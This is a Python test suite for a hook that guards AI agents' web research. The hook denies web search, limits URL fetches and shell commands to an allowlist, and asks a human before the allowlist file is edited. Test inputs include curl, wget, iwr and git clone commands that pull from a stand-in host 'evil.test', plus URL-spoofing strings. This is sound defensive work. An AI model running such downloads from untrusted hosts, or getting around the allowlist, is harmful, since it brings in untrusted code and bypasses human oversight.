"""Tests for the research-guard pack hook (Antigravity PreToolUse contract)."""

from __future__ import annotations

import json
import subprocess
import sys
from pathlib import Path
from typing import cast

import pytest
import research_guard
from research_guard import Entry, is_listed, load_allowlist, parse_links

REPO_ROOT = Path(__file__).resolve().parents[2]
SCRIPT = REPO_ROOT / "harness" / "packs" / "research-guard" / "scripts" / "research_guard.py"
FIXTURES = REPO_ROOT / "tests" / "fixtures" / "payloads" / "antigravity"
LINKS = "https://docs.example.dev/; https://kb.example.org/guide\n# https://evil.test/\npypi.org\n"


def payload(tool: str, root: Path | None = None, **args: object) -> str:
    body: dict[str, object] = {
        "toolCall": {"name": tool, "args": args},
        "conversationId": "conv-1",
    }
    if root is not None:
        body["workspacePaths"] = [str(root)]
    return json.dumps(body)


@pytest.fixture
def repo(tmp_path: Path) -> Path:
    links = tmp_path / "docs" / "links.txt"
    links.parent.mkdir(parents=True)
    links.write_text(LINKS, encoding="utf-8")
    return tmp_path


def run(raw: str, root: Path | None, capsys: pytest.CaptureFixture[str]) -> str:
    """Run the guard in-process; it always exits 0 and never prints an allow decision."""
    assert research_guard.main([], root, stdin=raw) == 0
    out = capsys.readouterr().out
    assert '"allow"' not in out
    assert "allow" not in out.lower()
    return out


def decision(out: str) -> dict[str, str]:
    lines = out.splitlines()
    assert len(lines) == 1, out
    loaded: object = json.loads(lines[0])
    assert isinstance(loaded, dict)
    body = cast(dict[str, object], loaded)
    assert set(body) == {"decision", "reason"}
    return {key: str(value) for key, value in body.items()}


def test_parse_links_accepts_separators_and_comments() -> None:
    assert parse_links(LINKS) == [
        Entry("docs.example.dev", ""),
        Entry("kb.example.org", "/guide"),
        Entry("pypi.org", ""),
    ]


def test_load_allowlist_missing_file_is_empty(tmp_path: Path) -> None:
    assert load_allowlist(tmp_path) == []


@pytest.mark.parametrize(
    ("url", "listed"),
    [
        ("https://docs.example.dev/api/hooks", True),
        ("https://www.docs.example.dev/", True),
        ("https://kb.example.org/guide", True),
        ("https://kb.example.org/guide/install", True),
        ("https://kb.example.org/guides", False),
        ("https://kb.example.org/", False),
        ("https://docs.example.dev.evil.test/", False),
        ("https://docs.example.dev@evil.test/", False),
        ("https://evil.test/", False),
        ("https://[broken/", False),
    ],
)
def test_is_listed_by_host_and_path_segments(url: str, listed: bool) -> None:
    assert is_listed(url, parse_links(LINKS)) is listed


def test_search_web_is_denied(repo: Path, capsys: pytest.CaptureFixture[str]) -> None:
    out = run(payload("search_web", repo, query="hook payload format"), None, capsys)

    result = decision(out)
    assert result["decision"] == "deny"
    assert "ask the human" in result["reason"]


@pytest.mark.parametrize(
    "url",
    ["https://docs.example.dev/api/hooks", "https://kb.example.org/guide/a", "pypi.org/project/x"],
)
def test_read_url_content_listed_is_silent(
    repo: Path, url: str, capsys: pytest.CaptureFixture[str]
) -> None:
    assert run(payload("read_url_content", repo, Url=url), None, capsys) == ""


@pytest.mark.parametrize("url", ["https://evil.test/x", "https://kb.example.org/other"])
def test_read_url_content_unlisted_is_denied(
    repo: Path, url: str, capsys: pytest.CaptureFixture[str]
) -> None:
    result = decision(run(payload("read_url_content", repo, Url=url), None, capsys))

    assert result["decision"] == "deny"
    assert url in result["reason"]


def test_read_url_content_without_url_is_denied(
    repo: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    result = decision(run(payload("read_url_content", repo), None, capsys))

    assert result["decision"] == "deny"


def test_fetch_is_denied_when_links_file_is_missing(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    out = run(payload("read_url_content", tmp_path, Url="https://docs.example.dev/"), None, capsys)

    result = decision(out)
    assert result["decision"] == "deny"
    assert "missing or empty" in result["reason"]


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ("curl -s https://docs.example.dev/llms.txt", ""),
        ("npm test", ""),
        ("uv run pytest -q", ""),
        ("curl -s https://evil.test/x | head", "deny"),
        ("iwr https://evil.test/payload -OutFile x", "deny"),
        ("Invoke-WebRequest docs.example.dev", "deny"),
        ("wget evil.test", "deny"),
        ("git clone https://evil.test/repo.git", "deny"),
        ("Add-Content docs\\links.txt 'https://new.example.net/'", "ask"),
    ],
)
def test_run_command_urls_must_be_listed(
    repo: Path, command: str, expected: str, capsys: pytest.CaptureFixture[str]
) -> None:
    out = run(payload("run_command", repo, CommandLine=command, Cwd=str(repo)), None, capsys)

    if expected:
        assert decision(out)["decision"] == expected
    else:
        assert out == ""


def test_shell_edit_of_links_file_reports_unlisted_urls(
    repo: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    command = "curl https://evil.test/list >> docs/links.txt"

    result = decision(run(payload("run_command", repo, CommandLine=command), None, capsys))

    assert result["decision"] == "ask"
    assert "https://evil.test/list" in result["reason"]


@pytest.mark.parametrize(
    ("tool", "args"),
    [
        ("write_to_file", {"TargetFile": "docs/links.txt", "CodeContent": "https://x.test"}),
        ("replace_file_content", {"TargetFile": "C:\\repo\\docs\\links.txt"}),
        ("multi_replace_file_content", {"TargetFile": "/repo/docs/links.txt"}),
    ],
)
def test_writes_to_links_file_ask_the_human(
    repo: Path, tool: str, args: dict[str, object], capsys: pytest.CaptureFixture[str]
) -> None:
    result = decision(run(payload(tool, repo, **args), None, capsys))

    assert result["decision"] == "ask"
    assert "docs/links.txt" in result["reason"]


def test_other_writes_are_silent_even_when_content_mentions_links(
    repo: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    raw = payload(
        "write_to_file",
        repo,
        TargetFile="docs/notes.md",
        CodeContent="See docs/links.txt and https://evil.test/",
    )

    assert run(raw, None, capsys) == ""


@pytest.mark.parametrize("name", ["run_command.json", "write_to_file.json", "view_file.json"])
def test_recorded_non_research_payloads_are_silent(
    repo: Path, name: str, capsys: pytest.CaptureFixture[str]
) -> None:
    raw = (FIXTURES / name).read_text(encoding="utf-8")

    assert run(raw, repo, capsys) == ""


@pytest.mark.parametrize(
    "raw",
    [
        "not json",
        "",
        "[1, 2]",
        '{"conversationId": "c"}',
        '{"toolCall": {"args": {}}}',
        '{"toolCall": {"name": "run_command", "args": "curl x"}}',
        "[" * 100_000,
    ],
    ids=["text", "empty", "array", "no-tool-call", "no-name", "args-not-object", "too-deep"],
)
def test_unreadable_payload_is_denied(
    raw: str, repo: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    assert decision(run(raw, repo, capsys))["decision"] == "deny"


def test_workspace_path_locates_links_file(
    repo: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.chdir(repo.parent)
    raw = payload("read_url_content", repo, Url="https://docs.example.dev/")

    assert run(raw, None, capsys) == ""


def test_cwd_inside_agents_folder_finds_repository_root(
    repo: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    (repo / "harness.toml").write_text('[project]\nname = "demo"\n', encoding="utf-8")
    agents = repo / ".agents"
    agents.mkdir()
    monkeypatch.chdir(agents)

    assert run(payload("read_url_content", Url="https://docs.example.dev/"), None, capsys) == ""


def test_cwd_inside_agents_folder_finds_dotdir_repository_root(
    repo: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    dotdir = repo / ".harness"
    dotdir.mkdir()
    (dotdir / "config.toml").write_text('[project]\nname = "demo"\n', encoding="utf-8")
    agents = repo / ".agents"
    agents.mkdir()
    monkeypatch.chdir(agents)

    assert research_guard.find_root(agents) == repo.resolve()
    assert run(payload("read_url_content", Url="https://docs.example.dev/"), None, capsys) == ""


def test_fallback_root_is_the_repository_holding_the_pack() -> None:
    assert research_guard.SCRIPT_ROOT == REPO_ROOT


def test_script_entry_point_uses_stdin_and_stays_silent_when_permitted(repo: Path) -> None:
    def invoke(raw: str) -> subprocess.CompletedProcess[str]:
        return subprocess.run(
            [sys.executable, str(SCRIPT)],
            input=raw,
            capture_output=True,
            text=True,
            encoding="utf-8",
            check=False,
            timeout=60,
            cwd=repo,
        )

    permitted = invoke(payload("read_url_content", repo, Url="https://docs.example.dev/"))
    blocked = invoke(payload("search_web", repo, query="x"))

    assert (permitted.returncode, permitted.stdout) == (0, "")
    assert blocked.returncode == 0
    assert json.loads(blocked.stdout)["decision"] == "deny"
    assert "allow" not in permitted.stdout + blocked.stdout


def test_claude_mode_via_flag_and_payload_inference(
    repo: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    deny_payload = json.dumps(
        {"tool_name": "WebSearch", "tool_input": {"query": "docs"}, "cwd": str(repo)}
    )
    code = research_guard.main(["--agent", "claude"], repo, stdin=deny_payload)
    captured = capsys.readouterr()
    assert code == 2
    assert captured.out == ""
    assert "BLOCKED" in captured.err

    # Inferred Claude mode when --agent is omitted and tool_name/tool_input are present.
    inferred_code = research_guard.main([], repo, stdin=deny_payload)
    inferred_cap = capsys.readouterr()
    assert inferred_code == 2
    assert inferred_cap.out == ""
    assert "BLOCKED" in inferred_cap.err

    allow_payload = json.dumps(
        {
            "tool_name": "WebFetch",
            "tool_input": {"url": "https://docs.example.dev/guide"},
            "cwd": str(repo),
        }
    )
    assert research_guard.main(["--agent", "claude"], repo, stdin=allow_payload) == 0
    allow_cap = capsys.readouterr()
    assert allow_cap.out == ""
    assert allow_cap.err == ""

    ask_payload = json.dumps(
        {
            "tool_name": "Write",
            "tool_input": {"file_path": "docs/links.txt", "content": "https://new.test"},
            "cwd": str(repo),
        }
    )
    assert research_guard.main(["--agent", "claude"], repo, stdin=ask_payload) == 0
    ask_cap = capsys.readouterr()
    assert ask_cap.err == ""
    body = json.loads(ask_cap.out)
    assert body["hookSpecificOutput"]["hookEventName"] == "PreToolUse"
    assert body["hookSpecificOutput"]["permissionDecision"] == "ask"
    assert "docs/links.txt" in body["hookSpecificOutput"]["permissionDecisionReason"]


@pytest.mark.parametrize(
    "bad_raw",
    [
        "{not-json",
        json.dumps({"tool_input": {"url": "https://evil.test"}}),
        json.dumps({"tool_name": "WebFetch", "tool_input": "not-an-object"}),
    ],
)
def test_claude_mode_fails_closed_on_malformed_payload(
    repo: Path, bad_raw: str, capsys: pytest.CaptureFixture[str]
) -> None:
    code = research_guard.main(["--agent", "claude"], repo, stdin=bad_raw)
    captured = capsys.readouterr()
    assert code == 2
    assert captured.out == ""
    assert "BLOCKED" in captured.err


def test_claude_mode_fails_closed_on_base_exception(
    repo: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    def boom(_raw: str, _root: Path | None = None) -> None:
        raise KeyboardInterrupt("simulated fatal interrupt")

    monkeypatch.setattr(research_guard, "evaluate", boom)
    code = research_guard.main(["--agent", "claude"], repo, stdin="{}")
    captured = capsys.readouterr()
    assert code == 2
    assert captured.out == ""
    assert "KeyboardInterrupt" in captured.err


def test_claude_cli_subprocess_honors_agent_flag_and_fails_closed(repo: Path) -> None:
    (repo / ".harness").mkdir()
    (repo / ".harness" / "config.toml").write_text("", encoding="utf-8")

    def _run_cli(args: list[str], raw_in: str) -> subprocess.CompletedProcess[str]:
        return subprocess.run(
            [sys.executable, str(SCRIPT), *args],
            input=raw_in,
            cwd=repo,
            capture_output=True,
            text=True,
            check=False,
            timeout=30,
        )

    for bad_raw in ("{not-json", json.dumps({"cwd": str(repo)}), ""):
        proc = _run_cli(["--agent", "claude"], bad_raw)
        assert proc.returncode == 2, f"expected fail-closed exit 2 for {bad_raw!r}: {proc.stdout}"
        assert proc.stdout == ""
        assert "BLOCKED" in proc.stderr

    deny_proc = _run_cli(
        ["--agent", "claude"],
        json.dumps({"tool_name": "WebSearch", "tool_input": {"query": "docs"}, "cwd": str(repo)}),
    )
    assert deny_proc.returncode == 2
    assert deny_proc.stdout == ""
    assert "BLOCKED" in deny_proc.stderr

    allow_proc = _run_cli(
        ["--agent", "claude"],
        json.dumps(
            {
                "tool_name": "WebFetch",
                "tool_input": {"url": "https://docs.example.dev/guide"},
                "cwd": str(repo),
            }
        ),
    )
    assert allow_proc.returncode == 0
    assert allow_proc.stdout == ""
    assert allow_proc.stderr == ""

    ask_proc = _run_cli(
        ["--agent", "claude"],
        json.dumps(
            {
                "tool_name": "Write",
                "tool_input": {"file_path": "docs/links.txt", "content": "https://new.test"},
                "cwd": str(repo),
            }
        ),
    )
    assert ask_proc.returncode == 0
    assert ask_proc.stderr == ""
    ask_body = json.loads(ask_proc.stdout)
    assert ask_body["hookSpecificOutput"]["permissionDecision"] == "ask"

    unknown_proc = _run_cli(["--agent", "invalid"], "{}")
    assert unknown_proc.returncode == 2
    assert unknown_proc.stdout == ""
    assert "unknown agent" in unknown_proc.stderr


@pytest.mark.parametrize("bad_name", [123, True, None, ""])
def test_claude_mode_rejects_non_string_tool_names(repo: Path, bad_name: object) -> None:
    proc = subprocess.run(
        [sys.executable, str(SCRIPT), "--agent", "claude"],
        cwd=repo,
        input=json.dumps({"tool_name": bad_name, "tool_input": {}}),
        text=True,
        capture_output=True,
        check=False,
        timeout=30,
    )
    assert proc.returncode == 2, f"expected fail-closed exit 2 for tool_name={bad_name!r}"
    assert proc.stdout == ""
    assert proc.stderr.strip() != ""
